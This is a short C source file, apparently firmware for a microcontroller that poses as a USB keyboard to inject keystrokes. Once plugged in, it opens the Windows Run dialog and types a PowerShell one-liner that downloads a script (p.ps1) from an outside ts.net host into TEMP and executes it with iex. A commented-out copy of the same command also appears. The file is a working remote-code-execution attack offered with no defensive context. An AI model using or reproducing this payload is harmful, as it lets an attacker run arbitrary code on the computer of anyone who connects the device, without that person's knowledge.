#include "payload.h"
#include "hid_driver.h"
#include "keymap.h"
#include "main.h"

void payload_run(void) {

    /* Wait for USB enumeration */
    HAL_Delay(1500);

    /* Open Run dialog (Win + R) */
    hid_send_key(MOD_LGUI, KEY_R);
    HAL_Delay(700);

    /* Type the full PowerShell one-liner directly into Run.
       C string escapes used here:
         \"  =  literal "
         \\  =  literal \  (so "\\p.ps1" types "\p.ps1")
    */
    hid_type_string("powershell -NoProfile -Command \"iwr https://stmproject.tail3b67a6.ts.net/p.ps1 -OutFile $env:TEMP\\p.ps1; iex (gc $env:TEMP\\p.ps1 -Raw)\"");// hid_type_string("iwr https://stmproject.tail3b67a6.ts.net/p.ps1 -OutFile $env:TEMP\p.ps1; iex (gc $env:TEMP\p.ps1 -Raw)");
    HAL_Delay(300);

    /* Press Enter to execute */
    hid_send_key(MOD_NONE, KEY_ENTER);
}
